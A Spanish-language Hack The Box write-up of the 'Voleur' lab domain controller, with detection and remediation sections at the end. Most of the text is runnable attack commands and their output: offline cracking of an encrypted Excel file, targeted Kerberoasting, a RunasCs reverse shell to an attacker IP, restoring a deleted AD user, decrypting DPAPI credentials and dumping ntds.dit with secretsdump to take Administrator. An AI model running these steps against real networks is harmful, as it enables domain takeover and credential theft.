---
title: "HTB — Voleur"
date: 2026-12-18 17:30:00 -0500
categories: [Writeups, HTB]
tags: [htb, windows, active-directory, kerberos, smb, office2john, bloodhound, targeted-kerberoast, runascs, ad-recycle-bin, dpapi, wsl, ntds, secretsdump]
logo: logo.png
image:
  path: banner.png
  alt: "Voleur — Hack The Box"
description: "Un dominio sin NTLM donde todo va por Kerberos: un Excel cifrado en un share regala contraseñas, un kerberoast dirigido nos da WinRM, resucitamos a un usuario borrado para leer sus secretos DPAPI y acabamos sacando el ntds.dit de un backup a través de WSL."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box |
| SO | Windows Server (controlador de dominio) con WSL |
| Dificultad | Media |
| IP | `<IP_VOLEUR>` |
| Técnicas | Autenticación solo Kerberos · Crackeo de Office (office2john) · BloodHound · Targeted Kerberoast (WriteSPN) · RunasCs · Papelera de reciclaje de AD (Restore-ADObject) · DPAPI (masterkey + credencial) · WSL · Backup de `ntds.dit` + secretsdump LOCAL · Pass-the-ticket con hash |

Voleur es un controlador de dominio con un detalle que condiciona toda la máquina: **NTLM está desactivado**. Cada herramienta tiene que ir por **Kerberos** (`-k`, tickets, `krb5.conf`), y el reloj tiene que estar sincronizado con el DC.

Empezamos con credenciales de `ryan.naylor`, como en un pentest interno. En el share **IT** hay un `Access_Review.xlsx` cifrado; su contraseña cae con `office2john` y dentro hay una revisión de accesos con contraseñas de dos cuentas de servicio y una nota sobre **Todd.Wolfe**, un usuario dado de baja y borrado... con la contraseña que se le puso al irse.

`svc_ldap` tiene **WriteSPN** sobre `svc_winrm`, así que un **kerberoast dirigido** nos da su contraseña y una shell por WinRM. `svc_ldap` además está en **Restore_Users**: con una shell suya (vía RunasCs) **restauramos a Todd** de la papelera de AD. Su perfil archivado en el share guarda una **credencial DPAPI** con la contraseña de `jeremy.combs`, que puede leer la carpeta de tercer nivel: ahí hay una clave SSH de `svc_backup` y una nota sobre **WSL**. Por el SSH del puerto **2222** entramos en el WSL del DC, desde donde se ve el disco de Windows y un **backup de `ntds.dit` y `SYSTEM`**. Con secretsdump sacamos el hash de `Administrator`, pedimos un ticket con él y entramos.

> [!note] Cadena de ataque
> nmap (DC + SSH 2222) → `/etc/hosts` + ntpdate → getTGT ryan.naylor → `nxc -k --shares` → share IT: `Access_Review.xlsx` cifrado → office2john + john → msoffcrypto-tool → contraseñas de svc_ldap y svc_iis + Todd.Wolfe borrado → BloodHound (`-k`): svc_ldap WriteSPN sobre svc_winrm + miembro de Restore_Users → targetedKerberoast → john → svc_winrm → `krb5.conf` + evil-winrm `-r` (user) → RunasCs como svc_ldap → `Get-ADObject -IncludeDeletedObjects` + `Restore-ADObject` Todd → perfil archivado de Todd: masterkey + credencial DPAPI → impacket-dpapi → jeremy.combs → Third-Line Support: `id_rsa` + nota de WSL → SSH 2222 como svc_backup → `/mnt/c/.../Backups`: `ntds.dit` + `SYSTEM` → secretsdump LOCAL → getTGT con el hash → evil-winrm Administrator (root).

## Reconocimiento

La ficha de la máquina da las credenciales de partida:

> As is common in real life Windows pentests, you will start the Voleur box with credentials for the following account: `ryan.naylor` / `<PASS_RYAN>`

```bash
mkdir voleur && cd voleur
sudo nmap -p- -Pn --min-rate 1000 <IP_VOLEUR> -oN ports.txt
```

```text
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
2222/tcp  open  EtherNetIP-1
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
...
```

Un DC normal (DNS, Kerberos, LDAP, SMB, WinRM) y un puerto que no encaja: **2222**. nmap lo etiqueta como EtherNetIP por el número, pero un 2222 en un Windows suele ser un **SSH** alternativo. Lo apuntamos para luego.

## Preparar Kerberos

Al no haber NTLM, el nombre del DC tiene que resolver y el reloj tiene que coincidir (Kerberos rechaza tickets con más de 5 minutos de desfase):

```bash
echo "<IP_VOLEUR> voleur.htb dc.voleur.htb" | sudo tee -a /etc/hosts
sudo ntpdate <IP_VOLEUR>
```

```text
CLOCK: time stepped by 28793.968567
```

El DC iba **8 horas** por delante. Pedimos un TGT para ryan y lo usamos en adelante:

```bash
impacket-getTGT voleur.htb/ryan.naylor:'<PASS_RYAN>'
export KRB5CCNAME=ryan.naylor.ccache
```

## Enumeración SMB

```bash
nxc smb dc.voleur.htb -u ryan.naylor -p '<PASS_RYAN>' -k --shares
```

```text
SMB   dc.voleur.htb  445  dc  [*]  x64 (name:dc) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB   dc.voleur.htb  445  dc  [+] voleur.htb\ryan.naylor:<PASS_RYAN>
SMB   dc.voleur.htb  445  dc  Share           Permissions     Remark
SMB   dc.voleur.htb  445  dc  -----           -----------     ------
SMB   dc.voleur.htb  445  dc  ADMIN$                          Remote Admin
SMB   dc.voleur.htb  445  dc  C$                              Default share
SMB   dc.voleur.htb  445  dc  Finance
SMB   dc.voleur.htb  445  dc  HR
SMB   dc.voleur.htb  445  dc  IPC$            READ            Remote IPC
SMB   dc.voleur.htb  445  dc  IT              READ
SMB   dc.voleur.htb  445  dc  NETLOGON        READ            Logon server share
SMB   dc.voleur.htb  445  dc  SYSVOL          READ            Logon server share
```

`(NTLM:False)` lo confirma. Hay tres shares de departamento (**Finance**, **HR**, **IT**) y ryan solo lee **IT**. Con smbclient por Kerberos:

```bash
impacket-smbclient -k -no-pass voleur.htb/ryan.naylor@dc.voleur.htb
```

```text
# use IT
# ls
drw-rw-rw-          0  ...  First-Line Support
# cd First-Line Support
# get Access_Review.xlsx
```

### El Excel cifrado

Al abrirlo pide contraseña. Como cualquier documento de Office cifrado, se puede atacar offline:

```bash
office2john Access_Review.xlsx > xlsx.hash
john xlsx.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

Con la contraseña (`<PASS_XLSX>`), le quitamos el cifrado y lo leemos en la terminal, sin necesidad de LibreOffice:

```bash
pip3 install --user msoffcrypto-tool pandas openpyxl
~/.local/bin/msoffcrypto-tool Access_Review.xlsx dec.xlsx -p '<PASS_XLSX>'
python3 -c "import pandas as p; print(p.read_excel('dec.xlsx').to_string())"
```

```text
                User                       Job Title               Permissions   Notes
0        Ryan.Naylor   First-Line Support Technician                       SMB   Has Kerberos Pre-Auth disabled temporarily to test legacy systems.
1       Marie.Bryant   First-Line Support Technician                       SMB   NaN
2       Lacey.Miller  Second-Line Support Technician   Remote Management Users   NaN
3         Todd.Wolfe  Second-Line Support Technician   Remote Management Users   Leaver. Password was reset to <PASS_TODD> and account deleted.
4       Jeremy.Combs   Third-Line Support Technician  Remote Management Users.   Has access to Software folder.
5      Administrator                   Administrator              Domain Admin   Not to be used for daily tasks!
8   Service Accounts                             NaN                       NaN   NaN
9         svc_backup                                            Windows Backup   Speak to Jeremy!
10          svc_ldap                             NaN             LDAP Services   P/W - <PASS_SVC_LDAP>
11           svc_iis                             NaN        IIS Administration   P/W - <PASS_SVC_IIS>
12         svc_winrm                             NaN         Remote Management   Need to ask Lacey as she reset this recently.
```

Esta tabla es el mapa de toda la máquina:

- Contraseñas en claro de **svc_ldap** y **svc_iis**.
- **Todd.Wolfe** fue dado de baja y **borrado**, pero sabemos la contraseña que tenía. Si conseguimos restaurarlo, vuelve a valer.
- **Jeremy.Combs** tiene acceso a otra carpeta, y "svc_backup: *Speak to Jeremy!*".
- **svc_winrm** es la cuenta con WinRM, pero su contraseña no aparece.
- Los tres niveles de soporte (First, Second, Third-Line) coinciden con las carpetas del share IT.

> [!tip] Lee las notas de los documentos internos como pistas
> Una revisión de accesos dice quién puede qué. Cada fila con una nota rara (baja, contraseña reseteada, "habla con X") suele ser un paso de la cadena.

## BloodHound por Kerberos

```bash
bloodhound-python -u ryan.naylor -p '<PASS_RYAN>' -k -d voleur.htb -ns <IP_VOLEUR> -dc dc.voleur.htb -c all --zip
```

Marcamos **svc_ldap** como owned y miramos su *Outbound Object Control*. En primer grado tiene **WriteSPN** sobre **svc_winrm**:

![svc_ldap tiene WriteSPN sobre svc_winrm](bh-svc_ldap-writespn.png)

Y en *Group Delegated Object Control* aparecen dos más, heredados por ser miembro de **Restore_Users**, que tiene **GenericWrite** sobre un usuario y sobre una OU. El nombre del grupo ya dice para qué sirve: restaurar objetos borrados.

![Restore_Users tiene GenericWrite sobre un usuario y una OU](bh-restore-users.png)

## Shell como svc_winrm

### Targeted Kerberoast

Con **WriteSPN** podemos ponerle un SPN a `svc_winrm`, pedir un ticket de servicio para él (que va cifrado con su contraseña) y crackearlo offline. `targetedKerberoast` hace las tres cosas y borra el SPN al terminar:

```bash
impacket-getTGT voleur.htb/svc_ldap:'<PASS_SVC_LDAP>'
export KRB5CCNAME=svc_ldap.ccache
git clone https://github.com/ShutdownRepo/targetedKerberoast ~/tk
python3 ~/tk/targetedKerberoast.py -k --no-pass -d voleur.htb -u svc_ldap --dc-host dc.voleur.htb --request-user svc_winrm -o winrm.hash
john winrm.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

```text
<PASS_SVC_WINRM> (?)
1g 0:00:00:05 DONE
```

### evil-winrm con Kerberos

evil-winrm por Kerberos necesita un `krb5.conf` que apunte al reino. netexec lo genera:

```bash
nxc smb dc.voleur.htb -u svc_winrm -p '<PASS_SVC_WINRM>' -k --generate-krb5-file krb5.conf
sudo cp krb5.conf /etc/krb5.conf
impacket-getTGT voleur.htb/svc_winrm:'<PASS_SVC_WINRM>'
export KRB5CCNAME=svc_winrm.ccache
evil-winrm -i dc.voleur.htb -r voleur.htb
```

Ojo: con `-r` hay que conectar por **nombre** (`dc.voleur.htb`), no por IP, porque el ticket se pide para el SPN del host. El `user.txt` está en el escritorio de `svc_winrm`.

## De svc_ldap a Todd.Wolfe

### Una shell como svc_ldap con RunasCs

Para usar los permisos de **Restore_Users** necesitamos ejecutar comandos como `svc_ldap`, que no tiene WinRM. **RunasCs** lanza un proceso con otras credenciales desde nuestra sesión actual (como en Pov). No viene en el Pwnbox:

```bash
wget https://github.com/antonioCoco/RunasCs/releases/download/v1.5/RunasCs.zip
unzip RunasCs.zip
```

El `upload` de evil-winrm se cae al ir por Kerberos:

```text
*Evil-WinRM* PS C:\Users\svc_winrm\Documents> upload RunasCs.exe
Info: Uploading .../RunasCs.exe to C:\Users\svc_winrm\Documents\RunasCs.exe
malloc_consolidate(): unaligned fastbin chunk detected
Aborted
```

Así que lo servimos por HTTP y lo descargamos desde la víctima:

```bash
python3 -m http.server 8000
```

```powershell
iwr http://<IP_ATACANTE>:8000/RunasCs.exe -o C:\Users\svc_winrm\Documents\r.exe
.\r.exe svc_ldap '<PASS_SVC_LDAP>' powershell -r <IP_ATACANTE>:4444
```

```text
[-] RunasCsException: WSAConnect failed with error code: 10061
```

El **10061** es *connection refused*: se nos olvidó dejar el listener. Con `nc -lvnp 4444` abierto en otra terminal, repetimos y llega la shell:

```text
PS C:\Windows\system32> whoami
voleur\svc_ldap
```

### Restaurar a Todd de la papelera de AD

Con la **Papelera de reciclaje de AD** activada, un objeto borrado no desaparece: queda en el contenedor *Deleted Objects* con sus atributos (incluida la contraseña) durante un tiempo, y quien tenga permisos puede restaurarlo.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true -and name -like "*Todd*"' -IncludeDeletedObjects
```

Copiamos el `ObjectGUID` que devuelve y:

```powershell
Restore-ADObject -Identity '<GUID_TODD>'
```

Desde la máquina atacante, la contraseña del Excel vuelve a funcionar:

```bash
nxc smb dc.voleur.htb -u todd.wolfe -p '<PASS_TODD>' -k --shares
```

```text
SMB   dc.voleur.htb  445  dc  [+] voleur.htb\todd.wolfe:<PASS_TODD>
SMB   dc.voleur.htb  445  dc  IT              READ
```

## DPAPI: de Todd a jeremy.combs

Todd era de *Second-Line Support*, y en esa carpeta del share IT está su **perfil archivado**. Un perfil de Windows guarda secretos cifrados con **DPAPI**: las credenciales que el usuario guardó (`Credentials\`) van cifradas con una **masterkey** (`Protect\<SID>\<GUID>`), y esa masterkey va cifrada con la contraseña del usuario. Teniendo la contraseña de Todd, podemos descifrarlo todo offline.

```bash
impacket-getTGT voleur.htb/todd.wolfe:'<PASS_TODD>'
export KRB5CCNAME=todd.wolfe.ccache
impacket-smbclient -k -no-pass voleur.htb/todd.wolfe@dc.voleur.htb
```

Dentro de `IT\Second-Line Support\...\todd.wolfe\AppData\Roaming\Microsoft\`:

```text
# cd Credentials
# ls
-rw-rw-rw-        398  Wed Jan 29 08:13:50 2025 772275FAD58525253490A9B0039791D3
# get 772275FAD58525253490A9B0039791D3
# cd ..\Protect
# ls
-rw-rw-rw-         24  Wed Jan 29 07:53:08 2025 CREDHIST
drw-rw-rw-          0  Wed Jan 29 10:13:09 2025 <SID_TODD>
-rw-rw-rw-         76  Wed Jan 29 07:53:08 2025 SYNCHIST
# cd <SID_TODD>
# ls
-rw-rw-rw-        740  Wed Jan 29 08:09:25 2025 08949382-134f-4c63-b93c-ce52efc0aa88
-rw-rw-rw-        900  Wed Jan 29 07:53:08 2025 BK-VOLEUR
-rw-rw-rw-         24  Wed Jan 29 07:53:08 2025 Preferred
# get 08949382-134f-4c63-b93c-ce52efc0aa88
```

> [!warning] Haz `get` de verdad antes de salir
> La primera vez solo hicimos `ls` en `Credentials` y luego impacket-dpapi falló con `No such file or directory`. Comprueba con `ls` en local que tienes los dos archivos.

Primero la masterkey, con el SID (el nombre de la carpeta) y la contraseña de Todd:

```bash
impacket-dpapi masterkey -file 08949382-134f-4c63-b93c-ce52efc0aa88 -sid <SID_TODD> -password '<PASS_TODD>'
```

```text
Decrypted key with User Key (MD4 protected)
Decrypted key: 0x<MASTERKEY>
```

Y con ella, la credencial:

```bash
impacket-dpapi credential -file 772275FAD58525253490A9B0039791D3 -key 0x<MASTERKEY>
```

```text
[CREDENTIAL]
LastWritten : 2025-01-29 12:55:19
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=Jezzas_Account
Username    : jeremy.combs
Unknown     : <PASS_JEREMY>
```

Todd tenía guardada la contraseña de **jeremy.combs**.

## jeremy.combs: la nota de WSL

El Excel decía que Jeremy tiene acceso a otra carpeta y que para `svc_backup` había que hablar con él. Entramos a IT como Jeremy:

```bash
impacket-getTGT voleur.htb/jeremy.combs:'<PASS_JEREMY>'
export KRB5CCNAME=jeremy.combs.ccache
impacket-smbclient -k -no-pass voleur.htb/jeremy.combs@dc.voleur.htb
```

```text
# use IT
# cd Third-Line Support
# ls
-rw-rw-rw-       2602  Thu Jan 30 11:11:29 2025 id_rsa
-rw-rw-rw-        186  Thu Jan 30 11:07:35 2025 Note.txt.txt
# get id_rsa
# get Note.txt.txt
```

```text
Jeremy,

I've had enough of Windows Backup! I've part configured WSL to see if we can utilize any of the backup tools from Linux.

Please see what you can set up.

Thanks,

Admin
```

**WSL** en el DC. Eso explica el puerto **2222**: es el SSH del Linux de WSL. Y la clave privada es de la cuenta de backups.

## WSL: root en Linux no es admin en Windows

```bash
chmod 600 id_rsa
ssh -i id_rsa -p 2222 svc_backup@<IP_VOLEUR>
```

```text
svc_backup@DC:~$ sudo -l
User svc_backup may run the following commands on DC:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
```

`sudo` sin contraseña, pero ser root **dentro de WSL** no da privilegios en Windows: el disco de Windows se monta en `/mnt/c` con los permisos del usuario de Windows que lanzó WSL. Lo que sí nos da es acceso a los archivos de ese disco, y la cuenta se llama *svc_backup* por algo:

```bash
ls -R "/mnt/c/IT/Third-Line Support/Backups"
```

```text
'/mnt/c/IT/Third-Line Support/Backups':
'Active Directory'   registry

'/mnt/c/IT/Third-Line Support/Backups/Active Directory':
ntds.dit  ntds.jfm

'/mnt/c/IT/Third-Line Support/Backups/registry':
SECURITY  SYSTEM
```

Un backup del **`ntds.dit`** (la base de datos de AD, con los hashes de todos los usuarios) y de la colmena **`SYSTEM`** (que guarda la clave de arranque con la que se descifra). Juntos son el dominio entero.

## Administrator

Nos los bajamos por `scp` desde la máquina atacante:

```bash
scp -P 2222 -i id_rsa "svc_backup@<IP_VOLEUR>:/mnt/c/IT/Third-Line\ Support/Backups/Active\ Directory/ntds.dit" .
scp -P 2222 -i id_rsa "svc_backup@<IP_VOLEUR>:/mnt/c/IT/Third-Line\ Support/Backups/registry/SYSTEM" .
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL | grep -i administrator
```

```text
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NT_HASH_ADMIN>:::
Administrator:aes256-cts-hmac-sha1-96:<AES256_ADMIN>
Administrator:aes128-cts-hmac-sha1-96:<AES128_ADMIN>
```

Sin NTLM no podemos hacer pass-the-hash directo, pero **el hash NT sirve para pedir un TGT** (es la clave RC4 de Kerberos del usuario). Con el ticket, evil-winrm:

```bash
impacket-getTGT voleur.htb/Administrator -hashes :<NT_HASH_ADMIN>
export KRB5CCNAME=Administrator.ccache
evil-winrm -i dc.voleur.htb -r voleur.htb
```

```text
*Evil-WinRM* PS C:\Users\Administrator\Documents> type C:\Users\Administrator\Desktop\root.txt
```

Root.

## Limpieza

- Todd.Wolfe sigue **restaurado**: volver a borrarlo (`Remove-ADUser todd.wolfe`) para dejar el dominio como estaba.
- Borrar `C:\Users\svc_winrm\Documents\r.exe` (RunasCs).
- El SPN temporal de `svc_winrm` ya lo quitó targetedKerberoast; comprobarlo con `Get-ADUser svc_winrm -Properties servicePrincipalName`.
- En la máquina atacante: `ntds.dit`, `SYSTEM`, `id_rsa`, los archivos DPAPI, `dec.xlsx`, los hashes, los `.ccache` y el zip de BloodHound. Y quitar la línea de `/etc/hosts` y el `/etc/krb5.conf`.

## Lecciones aprendidas

- **`(NTLM:False)` en nxc = todo por Kerberos.** `/etc/hosts` con el FQDN del DC, `ntpdate`, `getTGT` + `KRB5CCNAME`, y `-k` en cada herramienta. Conecta por nombre, nunca por IP.
- **evil-winrm por Kerberos** necesita `/etc/krb5.conf`: `nxc ... --generate-krb5-file` te lo da hecho.
- **El `upload` de evil-winrm se rompe con Kerberos** (`malloc_consolidate`). Plan B: `python3 -m http.server` + `iwr`.
- **Documentos de Office cifrados:** `office2john` + john, y `msoffcrypto-tool` + pandas para leerlos sin interfaz gráfica.
- **WriteSPN = targeted Kerberoast.** La contraseña tiene que ser crackeable, pero si lo es, es el camino más rápido a esa cuenta.
- **RunasCs para usar credenciales de una cuenta sin WinRM.** Error 10061 = no hay listener.
- **Usuarios "dados de baja" pueden volver.** Con la papelera de AD activada y un grupo tipo *Restore_Users*, `Get-ADObject -IncludeDeletedObjects` + `Restore-ADObject`.
- **Perfil + contraseña = secretos DPAPI.** Masterkey de `Protect\<SID>\` con el SID y la contraseña, luego cada archivo de `Credentials\`.
- **Un puerto 2222 en un Windows puede ser WSL.** Root en WSL no es admin de Windows, pero `/mnt/c` da acceso a los archivos.
- **Un backup de `ntds.dit` + `SYSTEM` es el dominio entero:** `secretsdump LOCAL`.
- **Sin NTLM, el hash NT sigue valiendo:** `getTGT -hashes` y pass-the-ticket.

## Cadena de ataque

```text
nmap -p- → DC (88, 389, 445, 5985) + 2222
  → /etc/hosts (voleur.htb, dc.voleur.htb) + ntpdate (+8h)
  → getTGT ryan.naylor → nxc smb -k --shares → (NTLM:False) → IT legible
  → IT\First-Line Support\Access_Review.xlsx → office2john + john → msoffcrypto-tool
  → svc_ldap + svc_iis en claro, Todd.Wolfe borrado con su contraseña
  → bloodhound-python -k → svc_ldap WriteSPN sobre svc_winrm + miembro de Restore_Users
  → targetedKerberoast -k → john → svc_winrm
  → nxc --generate-krb5-file → getTGT → evil-winrm -r (user)
  → upload falla (Kerberos) → http.server + iwr → RunasCs svc_ldap → reverse shell
  → Get-ADObject -IncludeDeletedObjects → Restore-ADObject Todd.Wolfe
  → IT\Second-Line Support: perfil de todd → Protect\<SID>\masterkey + Credentials\<archivo>
  → impacket-dpapi masterkey (sid + password) → impacket-dpapi credential → jeremy.combs
  → IT\Third-Line Support: id_rsa + Note.txt (WSL para backups)
  → ssh -p 2222 svc_backup (WSL, sudo ALL, pero sin admin en Windows)
  → /mnt/c/IT/Third-Line Support/Backups: ntds.dit + SYSTEM
  → scp → secretsdump LOCAL → hash NT de Administrator
  → getTGT -hashes → evil-winrm -r Administrator (root)
```

## Visión defensiva

- **Detección:** peticiones de TGS para cuentas a las que se acaba de añadir un SPN (5136 sobre `servicePrincipalName` seguido de 4769 con RC4); restauraciones de objetos borrados (5138); accesos al share IT a carpetas de perfiles y a archivos de `Protect\`/`Credentials\`; inicios de sesión de `svc_ldap` con logon tipo 2/9 desde un proceso de otro usuario (RunasCs); conexiones SSH al 2222 del DC; lectura o copia de `ntds.dit` fuera de los procesos de AD; un TGT de `Administrator` pedido desde una IP que no es de administración.
- **Mitigación:** no guardar contraseñas en documentos (aunque estén cifrados) ni en shares; contraseñas largas en las cuentas de servicio o, mejor, gMSA; revisar quién tiene WriteSPN y quién está en grupos con permiso de restaurar objetos; al dar de baja a alguien, borrar también su perfil archivado y no dejar contraseñas conocidas; no instalar WSL ni servicios SSH en un DC; los backups de AD, cifrados y fuera de los shares de usuarios.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| `Access_Review.xlsx` en el share IT con contraseñas en claro y cifrado débil | Crítico | Sacar las contraseñas del documento; gestor de secretos; contraseña fuerte si hay que cifrarlo |
| svc_ldap con WriteSPN sobre svc_winrm y contraseña de svc_winrm crackeable | Alto | Quitar el permiso; contraseñas de 25+ caracteres o gMSA en cuentas de servicio; AES en lugar de RC4 |
| svc_ldap en Restore_Users | Medio | Limitar la restauración de objetos borrados a administradores de nivel 0 |
| Usuario dado de baja con contraseña conocida y perfil archivado accesible | Alto | Contraseña aleatoria al deshabilitar; borrar o proteger los perfiles archivados |
| Credencial de jeremy.combs guardada con DPAPI en el perfil de Todd | Alto | Prohibir el guardado de credenciales de dominio en el Administrador de credenciales; rotar la contraseña |
| Clave SSH de svc_backup en un share | Alto | Retirar la clave del share; regenerarla; acceso por SSH solo desde equipos de administración |
| WSL con SSH expuesto en un DC | Alto | Desinstalar WSL del DC; un DC no debe tener servicios adicionales |
| Backup de `ntds.dit` + `SYSTEM` legible desde WSL / share IT | Crítico | Guardar los backups de AD cifrados, fuera del DC y con acceso solo para el equipo de backups; rotar `krbtgt` y las contraseñas privilegiadas |
